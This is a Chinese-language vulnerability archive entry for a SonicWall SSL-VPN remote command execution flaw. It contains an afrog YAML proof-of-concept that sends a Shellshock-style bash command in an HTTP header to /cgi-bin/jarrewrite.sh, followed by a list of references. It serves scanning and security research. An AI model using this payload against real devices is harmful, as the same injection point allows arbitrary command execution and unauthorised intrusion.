---
title: 'sonicwall-ssl-vpn-rce: SonicWall SSL-VPN 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: sonicwall
product: SonicWall SSL-VPN
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sonicwall-ssl-vpn-rce.yaml
biupoc_url: https://poc.biu.life/ti/fM6J8BQof8qu2Pqqb-d7--YMoN63CXgj5PmmUliJf5fA6drWBgfX7nnLcNHzTWcHGlK-j9IACPlAaD7XrHALotnGXZhUqkoDYDZymtH6v9DA9H_rXT3How
references:
- https://github.com/emadshanab/goby_poc5/blob/main/SonicWall%20SSL-VPN%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.json
- https://cloud.tencent.com/developer/article/1787175
- https://zhuanlan.zhihu.com/p/347633288
- https://blog.csdn.net/qq_41832837/article/details/113471138
- https://www.pldsec.com/servicedetail.aspx?id=FA69F980D18E022E
- https://juejin.cn/post/6976255792026484749
- https://nosec.org/m/share/4662.html
- https://www.anquanke.com/post/id/229782
- https://github.com/Al1ex/SonicWall
- https://www.exploit-db.com/exploits/49499
- https://darrenmartyn.ie/2021/01/24/visualdoor-sonicwall-ssl-vpn-exploit
- https://zhuanlan.zhihu.com/p/347804430
- https://aqzt.com/12016.html
---

# sonicwall-ssl-vpn-rce: SonicWall SSL-VPN 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fM6J8BQof8qu2Pqqb-d7--YMoN63CXgj5PmmUliJf5fA6drWBgfX7nnLcNHzTWcHGlK-j9IACPlAaD7XrHALotnGXZhUqkoDYDZymtH6v9DA9H_rXT3How) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：SonicWall SSL-VPN
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

SonicWall SSL-VPN 远程命令执行在1月24日被公开 EXP，此设备存在远程命令执行漏洞app="SONICWALL-SSL-VPN"

## PoC

```yaml
id: sonicwall-ssl-vpn-rce

info:
    name: SonicWall SSL-VPN 远程命令执行漏洞
    author: sharecast
    severity: high
    description: |
        SonicWall SSL-VPN 远程命令执行在1月24日被公开 EXP，此设备存在远程命令执行漏洞
        app="SONICWALL-SSL-VPN"
    reference:
        - http://wiki.peiqi.tech/wiki/iot/SonicWall/SonicWall%20SSL-VPN%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html

set:
    r1: randomInt(40000, 44800)
    r2: randomInt(1140000, 1144800)
rules:
    r0:
        request:
            method: GET
            path: /cgi-bin/jarrewrite.sh
            headers:
                X-Test: () { :; }; echo ; /bin/bash -c 'expr {{r1}} - {{r2}}'
        expression: response.status == 200 && response.body.bcontains(bytes(string(r1 - r2)))
expression: r0()
```

独立文件：[`pocs/2025/2025_sonicwall-ssl-vpn-rce-sonicwall-ssl-vpn-远程命令执行漏洞.yaml`](../../pocs/2025/2025_sonicwall-ssl-vpn-rce-sonicwall-ssl-vpn-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/sonicwall-ssl-vpn-rce.yaml
- https://github.com/emadshanab/goby_poc5/blob/main/SonicWall%20SSL-VPN%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.json
- https://cloud.tencent.com/developer/article/1787175
- https://zhuanlan.zhihu.com/p/347633288
- https://blog.csdn.net/qq_41832837/article/details/113471138
- https://www.pldsec.com/servicedetail.aspx?id=FA69F980D18E022E
- https://juejin.cn/post/6976255792026484749
- https://nosec.org/m/share/4662.html
- https://www.anquanke.com/post/id/229782
- https://github.com/Al1ex/SonicWall
- https://www.exploit-db.com/exploits/49499
- https://darrenmartyn.ie/2021/01/24/visualdoor-sonicwall-ssl-vpn-exploit
- https://zhuanlan.zhihu.com/p/347804430
- https://aqzt.com/12016.html
